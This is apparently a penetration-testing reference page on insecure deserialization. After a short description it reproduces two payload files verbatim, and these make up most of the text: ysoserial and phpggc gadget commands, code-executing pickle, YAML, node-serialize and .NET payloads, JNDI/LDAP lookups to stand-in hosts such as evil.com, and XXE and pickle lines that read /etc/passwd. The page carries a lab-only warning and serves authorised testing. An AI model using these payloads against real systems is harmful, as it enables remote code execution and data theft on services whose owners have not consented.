<!-- status: done -->
## WEB-HUNT-33 · Deserialization {#web-hunt-33}

> **Source — OWASP-Hunting v1.0.2** · repo category `Deserialization` · group *Server-side*. Imported verbatim: description, attack vectors, testing approach and **all payload files** (payloads unmodified). [OWASP-Hunting]
>
> **SRB topic:** [WEB-SRV-04 · Insecure Deserialization](#web-srv-04)

> ⚠ **Lab / authorised use only — payloads here can modify data, execute code, or disrupt service.** Use non-destructive proofs; never run in production.

### In plain English [SRB]
Untrusted serialized objects are rebuilt by the app, so a crafted object triggers gadget chains — classically full RCE.

### Description
Insecure deserialization vulnerabilities occur when untrusted data is used to abuse the logic of an application, inflict a denial of service attack, or execute arbitrary code upon deserialization. This is particularly dangerous in applications that serialize and deserialize objects.

### Common Attack Vectors
- Cookie values
- API requests (JSON, XML, YAML)
- Session data
- Cached data
- Message queues
- File uploads

### Testing Approach
Submit serialized objects with malicious payloads to test if the application deserializes untrusted data without proper validation.

### Payload files — imported verbatim [OWASP-Hunting]

<details class="payloads"><summary><code>additional-library-payloads.txt</code> — 171 lines [OWASP-Hunting]</summary>

~~~~text
# Deserialization: Additional Libraries and Detection Payloads
# Prefer the inert callback probes (DNS or HTTP to a host you control) before any gadget that runs code. Replace oast.example.test.

# Java URLDNS gadget (inert, DNS only; works with no extra libraries): generate with ysoserial
java -jar ysoserial.jar URLDNS http://<unique-token>.oast.example.test > urldns.bin
java -jar ysoserial.jar URLDNS http://<unique-token>.oast.example.test | base64 -w0
# Java Serialized stream magic: AC ED 00 05 (hex) / rO0AB (base64) / H4sIAAAAAAAA + rO0 (gzip then base64)

# Java: other inert or low-impact detection gadgets
java -jar ysoserial.jar JRMPClient oast.example.test:1099
java -jar ysoserial.jar CommonsCollections6 'nslookup <unique-token>.oast.example.test'
java -jar ysoserial.jar CommonsBeanutils1 'nslookup <unique-token>.oast.example.test'
java -jar ysoserial.jar Spring1 'nslookup <unique-token>.oast.example.test'
java -jar ysoserial.jar Hibernate1 'nslookup <unique-token>.oast.example.test'
java -jar ysoserial.jar ROME 'nslookup <unique-token>.oast.example.test'
java -jar ysoserial.jar Click1 'nslookup <unique-token>.oast.example.test'
java -jar ysoserial.jar Jdk7u21 'nslookup <unique-token>.oast.example.test'

# Java: where serialized data hides (look for these in requests)
Cookie: JSESSIONID=...; rememberMe=rO0AB...
Cookie: rememberMe=<base64 AES-CBC/GCM encrypted serialized object>
POST body octet-stream beginning with AC ED 00 05
javax.faces.ViewState (JSF) value beginning with rO0AB
X-Java-Serialized-Object: true
Content-Type: application/x-java-serialized-object
Content-Type: application/x-java-jnlp-file
/invoker/JMXInvokerServlet
/invoker/EJBInvokerServlet
/jmx-console/
t3:// and t3s:// (Oracle WebLogic T3 on 7001)
iiop:// (CORBA)
jnp:// (JBoss naming)

# XStream (XML): detection probe (a reachable URL triggers a DNS interaction when the type is processed)
<java.net.URL>http://<unique-token>.oast.example.test/</java.net.URL>
<map><entry><url>http://<unique-token>.oast.example.test/</url><string>x</string></entry></map>
<sorted-set><string>x</string></sorted-set>
<java.util.Date>2020-01-01 00:00:00.0 UTC</java.util.Date>
<dynamic-proxy><interface>java.lang.Comparable</interface><handler class="java.beans.EventHandler"><target class="java.lang.ProcessBuilder"><command><string>hostname</string></command></target><action>start</action></handler></dynamic-proxy>
<tree-map><entry><string>a</string><string>b</string></entry></tree-map>
<xstream-marker/>

# SnakeYAML (Java YAML): detection and class-loading probes (CVE-2022-1471 style constructor use)
!!java.net.URL ["http://<unique-token>.oast.example.test/yaml-marker"]
!!java.net.URI ["http://<unique-token>.oast.example.test/yaml-marker"]
!!java.util.HashMap {? !!java.net.URL ["http://<unique-token>.oast.example.test/yaml-marker"] : x}
!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://oast.example.test/yaml-marker.jar"]]]]
!!java.lang.ProcessBuilder [["hostname"]]
!!com.example.app.UnknownClass {}
!!java.io.File ["/tmp/yaml-marker"]
!!java.util.ArrayList [1,2,3]
a: !!java.util.Date [0]

# Jackson polymorphic typing (enableDefaultTyping / @JsonTypeInfo): detection probes
["java.net.URL","http://<unique-token>.oast.example.test/jackson-marker"]
["java.util.HashMap",{"a":"b"}]
{"@class":"java.net.URL","@type":"x"}
["com.example.app.UnknownClass",{}]
["org.springframework.context.support.ClassPathXmlApplicationContext","http://oast.example.test/jackson-marker.xml"]
["com.sun.rowset.JdbcRowSetImpl",{"dataSourceName":"ldap://oast.example.test:1389/marker","autoCommit":true}]
["org.apache.xbean.propertyeditor.JndiConverter",{"asText":"ldap://oast.example.test:1389/marker"}]
["ch.qos.logback.core.db.DriverManagerConnectionSource",{"url":"jdbc:h2:mem:marker"}]
{"@type":"java.lang.Exception"}

# Fastjson (Alibaba): autoType detection probes
{"@type":"java.net.Inet4Address","val":"<unique-token>.oast.example.test"}
{"@type":"java.net.Inet6Address","val":"<unique-token>.oast.example.test"}
{"@type":"java.net.InetSocketAddress"{"address":,"val":"<unique-token>.oast.example.test"}}
{"a":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://oast.example.test:1389/marker","autoCommit":true}}
{"@type":"java.lang.AutoCloseable"
[{"@type":"java.lang.Exception","@type":"com.example.app.Unknown"}]
{"@type":"com.alibaba.fastjson.JSONObject","x":{"@type":"java.net.URL","val":"http://<unique-token>.oast.example.test/"}}

# Hessian / Burlap / Kryo / XMLDecoder / JBoss Marshalling (Java binary and XML formats): where they appear
Content-Type: x-application/hessian
Content-Type: application/x-hessian
Content-Type: application/x-kryo
<java version="1.8.0" class="java.beans.XMLDecoder"><object class="java.net.URL"><string>http://<unique-token>.oast.example.test/xmldecoder-marker</string></object></java>
<java><object class="java.lang.ProcessBuilder"><array class="java.lang.String" length="1"><void index="0"><string>hostname</string></void></array><void method="start"/></object></java>

# .NET Json.NET (Newtonsoft) TypeNameHandling: detection probes
{"$type":"System.Net.WebClient, System","x":1}
{"$type":"System.Uri, System","UriString":"http://<unique-token>.oast.example.test/jsonnet-marker"}
{"$type":"System.Collections.Generic.List`1[[System.Uri, System]], mscorlib","$values":[{"$type":"System.Uri, System","UriString":"http://<unique-token>.oast.example.test/"}]}
{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start","MethodParameters":{"$type":"System.Collections.ArrayList, mscorlib","$values":["cmd","/c hostname"]},"ObjectInstance":{"$type":"System.Diagnostics.Process, System"}}
{"$type":"System.Configuration.Install.AssemblyInstaller, System.Configuration.Install","Path":"file:///tmp/marker.dll"}
{"$type":"UnknownType, UnknownAssembly"}
{"$type":"Marker.NonExistent, Marker"}

# .NET: formats and where they hide
Cookie: __VIEWSTATE=/wEP...  (with __VIEWSTATEGENERATOR; check MAC and machineKey)
__VIEWSTATE=/wEPDwUKLTE...
Content-Type: application/x-www-form-urlencoded with __EVENTVALIDATION
AAEAAAD///// (BinaryFormatter base64 prefix)
/wEy (ObjectStateFormatter base64 prefix)
<ObjectDataProvider MethodName="Start"> (XAML)
Content-Type: application/soap+xml with a SoapFormatter body
ysoserial.exe -f Json.Net -g ObjectDataProvider -c "hostname" -o raw
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "hostname"
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "hostname" --path="/page.aspx" --apppath="/" --decryptionalg="AES" --decryptionkey="<key>" --validationalg="SHA1" --validationkey="<key>"

# PHP: unserialize, POP chains and Phar (see also PHP serialization in deserialization-payloads.txt)
a:1:{i:0;O:8:"stdClass":0:{}}
O:7:"Marker":1:{s:4:"data";s:6:"marker";}
a:2:{i:0;s:1:"a";i:1;R:2;}
O:21:"JDatabaseDriverMysqli":0:{}
phpggc -l
phpggc Monolog/RCE1 system 'hostname'
phpggc Laravel/RCE9 system 'hostname'
phpggc Symfony/RCE4 system 'hostname'
phpggc Guzzle/FW1 /tmp/marker /tmp/local-file
phpggc -p phar -o /tmp/marker.phar Monolog/RCE1 system 'hostname'
phar://uploads/avatar.jpg/marker
phar://./uploads/avatar.jpg
# PHP before 8.0: filesystem functions (file_exists, is_dir, filesize, getimagesize and others) unserialize Phar metadata when given a phar:// path
file_exists('phar://uploads/avatar.jpg')
getimagesize('phar://uploads/avatar.jpg')
# PHP 8.0 and later: metadata is unserialized only when read explicitly, so the two probes above give a negative result; test for these sinks instead
(new Phar('phar://uploads/avatar.jpg'))->getMetadata()
(new PharData('phar://uploads/archive.tar'))->getMetadata()

# Python: pickle, PyYAML, jsonpickle, shelve, marshal and numpy/pandas loaders
gASVKgAAAAAAAACMCGJ1aWx0aW5zlIwFcHJpbnSUk5SMDXBpY2tsZS1tYXJrZXKUhZRSlC4=
cposix\nsystem\n(S'hostname'\ntR.
!!python/object/apply:os.system ["hostname"]
!!python/object/new:os.system ["hostname"]
!!python/object/apply:subprocess.check_output [["hostname"]]
!!python/name:os.system
{"py/object":"os.system","py/reduce":[{"py/type":"os.system"},{"py/tuple":["hostname"]}]}
{"py/reduce":[{"py/function":"os.system"},{"py/tuple":["hostname"]}]}
numpy.load('file.npy', allow_pickle=True)
pandas.read_pickle('file.pkl')
torch.load('model.pt')
joblib.load('model.joblib')
yaml.load(data)
yaml.load(data, Loader=yaml.Loader)
yaml.unsafe_load(data)
pickle.loads(data)
shelve.open('file')
marshal.loads(data)
dill.loads(data)

# Ruby: Marshal, YAML (Psych) and Oj
"\x04\bo:\x0bMarker\x00"
--- !ruby/object:Gem::Installer {}
--- !ruby/object:Gem::SpecFetcher {}
--- !ruby/object:Gem::Requirement {requirements: [!ruby/object:Gem::Version {version: "1"}]}
--- !ruby/object:OpenStruct {table: {marker: x}}
--- !ruby/hash:ActionController::Parameters {}
YAML.load(data)
Marshal.load(data)
Oj.load(data, mode: :object)
{"^o":"Marker","x":1}
Psych.unsafe_load(data)

# Node.js: node-serialize and funcster-style IIFE in JSON (older, vulnerable libraries only)
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('hostname',function(e,s){})}()"}
{"rce":"_$$ND_FUNC$$_function(){return 'marker'}()"}
{"__js_function":"function(){return 'marker'}"}
serialize.unserialize(data)

# Detection of the format from a response or cookie (decode and check the first bytes)
echo '<value>' | base64 -d | xxd | head
echo '<value>' | base64 -d | file -
echo '<value>' | base64 -d | gunzip | xxd | head
# AC ED 00 05  Java serialized
# 80 03 / 80 04 / 80 05  Python pickle protocol 3/4/5
# 04 08  Ruby Marshal
# 4F 3A  PHP (O:)
# 00 01 00 00 00 FF FF FF FF  .NET BinaryFormatter
# 1F 8B  gzip wrapper
~~~~

</details>

<details class="payloads"><summary><code>deserialization-payloads.txt</code> — 215 lines [OWASP-Hunting]</summary>

~~~~text
# Deserialization Payloads

# Java serialized object patterns
rO0ABXNy
aced0005
H4sIAAAAAAAA

# PHP serialization
O:8:"stdClass":0:{}
a:1:{i:0;s:5:"admin";}
O:4:"User":1:{s:4:"role";s:5:"admin";}
O:10:"Evil_Class":0:{}

# Python pickle
\x80\x03cos
(S'whoami'
tR.

# .NET deserialization
AAEAAAD/////

# JSON deserialization attacks
{"@type":"java.net.URL","val":"http://attacker.com"}
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('calc')}()"}

# YAML deserialization
!!python/object/apply:os.system ['calc']
!!python/object/new:os.system [calc]

# XML deserialization/XXE
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>

# Base64 encoded payloads
# Java: rO0ABXNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZQ==
# PHP: TzoxMDoiRXZpbF9DbGFzcyI6MDp7fQ==

# Gadget chains (Java)
CommonsCollections1
CommonsCollections2
CommonsCollections3
CommonsCollections4
CommonsCollections5
CommonsCollections6
Groovy1
Spring1
Spring2

# Node.js deserialization
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('ls')}()"}
{"__proto__":{"isAdmin":true}}

# Ruby Marshal
\x04\x08o:\x10User\x06:\x0arole:\x0aadmin

# Advanced Java gadget chains
# Apache Commons Collections
org.apache.commons.collections.Transformer
org.apache.commons.collections.functors.InvokerTransformer
org.apache.commons.collections.functors.ChainedTransformer
org.apache.commons.collections.functors.ConstantTransformer
org.apache.commons.collections.keyvalue.TiedMapEntry
org.apache.commons.collections.map.LazyMap

# Spring Framework
org.springframework.context.support.ClassPathXmlApplicationContext
org.springframework.beans.factory.config.PropertyPathFactoryBean

# C3P0
com.mchange.v2.c3p0.impl.PoolBackedDataSourceBase
com.mchange.v2.c3p0.JndiRefForwardingDataSource

# Hibernate
org.hibernate.engine.spi.TypedValue
org.hibernate.tuple.component.AbstractComponentTuplizer

# Vaadin
com.vaadin.data.util.NestedMethodProperty
com.vaadin.data.util.PropertysetItem

# Advanced PHP serialization
O:8:"stdClass":1:{s:4:"code";s:10:"phpinfo();";}
O:11:"PDOStatement":0:{}
a:2:{i:0;O:8:"stdClass":0:{}i:1;s:5:"admin";}
O:12:"SplFileObject":1:{s:0:"";s:11:"/etc/passwd";}

# PHP object injection with magic methods
O:10:"Evil_Class":1:{s:8:"filename";s:11:"/etc/passwd";}
O:4:"User":2:{s:2:"id";i:1;s:4:"role";s:5:"admin";}
O:7:"PhpCode":1:{s:4:"code";s:6:"system";}

# Advanced Python pickle
\x80\x03csubprocess\ncheck_output\n(S'ls'\ntR.
\x80\x03csubprocess\nPopen\n(S'calc'\ntR.
\x80\x03cos\nsystem\n(S'whoami'\ntR.
cos\nsystem\n(S'cat /etc/passwd'\ntR.

# Python pickle RCE variants
c__builtin__\neval\n(S'__import__("os").system("ls")'\ntR.
\x80\x03c__builtin__\nexec\n(S'import os;os.system("whoami")'\ntR.

# .NET BinaryFormatter
AAEAAAD/////AQAAAAAAAAAMAgAAAE1TeXN0ZW0u
AAEAAAD/////AQAAAAAAAAAEAQAAAClT

# .NET ObjectStateFormatter
/wEy

# .NET SoapFormatter
<SOAP-ENV:Envelope

# ViewState exploitation (.NET)
__VIEWSTATE=/wEPDwUKLTY5NDY
__VIEWSTATEGENERATOR=CA0B0334

# JSON deserialization with type confusion
{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework"}
{"__type":"System.IO.FileInfo"}
{"@class":"java.net.URL","val":"http://evil.com"}

# Jackson polymorphic deserialization
["ch.qos.logback.core.db.DriverManagerConnectionSource",{"url":"jdbc:h2:mem:"}]
["org.apache.xbean.propertyeditor.JndiConverter",{"asText":"ldap://evil.com/"}]
["com.sun.rowset.JdbcRowSetImpl",{"dataSourceName":"ldap://evil.com/","autoCommit":true}]

# Fastjson exploitation
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://evil.com/Exploit","autoCommit":true}
{"@type":"java.net.Inet4Address","val":"evil.com"}
{"@type":"java.net.URL","val":"http://evil.com"}

# YAML deserialization (Python)
!!python/object/apply:subprocess.Popen [['calc']]
!!python/object/new:os.system [calc]
!!python/object/apply:os.system ['whoami']

# YAML deserialization (Ruby)
--- !ruby/object:Gem::Installer
i: x
--- !ruby/object:Gem::Requirement
requirements: !ruby/object:Gem::Package::TarReader

# Node.js prototype pollution
{"__proto__":{"isAdmin":true}}
{"constructor":{"prototype":{"isAdmin":true}}}
{"__proto__":{"shell":"/bin/sh"}}

# Node.js VM escape
{"rce":"_$$ND_FUNC$$_function(){return require('child_process').execSync('whoami').toString()}()"}
{"eval":"_$$ND_FUNC$$_function(){return global.process.mainModule.require('child_process').execSync('id').toString()}()"}

# Ruby YAML deserialization
--- !ruby/object:Gem::Installer\ni: x\n--- !ruby/object:Gem::SpecFetcher\ni: y
!ruby/object:Gem::Requirement {requirements: [[!, !ruby/object:Gem::Package::TarReader {}}]}

# Java RMI exploitation
rmi://evil.com:1099/Object
rmi://127.0.0.1:1099/Exploit

# JNDI injection patterns
ldap://evil.com/Exploit
ldaps://evil.com/Exploit
rmi://evil.com/Exploit
dns://evil.com/Exploit
iiop://evil.com/Exploit
corba://evil.com/Exploit

# Java gadget chain references
ysoserial.payloads.CommonsCollections1
ysoserial.payloads.CommonsCollections2
ysoserial.payloads.CommonsCollections3
ysoserial.payloads.CommonsCollections4
ysoserial.payloads.CommonsCollections5
ysoserial.payloads.CommonsCollections6
ysoserial.payloads.CommonsCollections7
ysoserial.payloads.Groovy1
ysoserial.payloads.Spring1
ysoserial.payloads.Spring2
ysoserial.payloads.ROME
ysoserial.payloads.JDK7u21
ysoserial.payloads.Jython1
ysoserial.payloads.Click1
ysoserial.payloads.Wicket1

# Base64 encoded Java serialized objects
rO0ABXNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZQ==
rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAU=
rO0ABXNyABFqYXZhLnV0aWwuSGFzaFNldABA

# PHP Phar deserialization
phar://exploit.phar/test.txt
phar://./exploit.phar
phar://exploit.jpg/test.txt

# AMF (Action Message Format)
\x00\x03\x00\x00\x00\x01

# MessagePack
\x81\xa4eval\xa6system

# Pickle bytecode patterns
c__builtin__\ngetattr\n
c__builtin__\n__import__\n
cos\nsystem\n
csubprocess\ncall\n
csubprocess\ncheck_output\n

# Serialization headers detection
\xac\xed\x00\x05  # Java serialization
O:  # PHP serialization
\x80\x03  # Python pickle protocol 3
\x80\x04  # Python pickle protocol 4
\x04\x08  # Ruby Marshal
AAEAAAD  # .NET BinaryFormatter
/wE  # .NET ObjectStateFormatter
~~~~

</details>

### Sources
OWASP-Hunting v1.0.2 — repo category `Deserialization` (README + additional-library-payloads.txt, deserialization-payloads.txt), MIT-licensed. Cross-ref: WEB-SRV-04 · Insecure Deserialization.
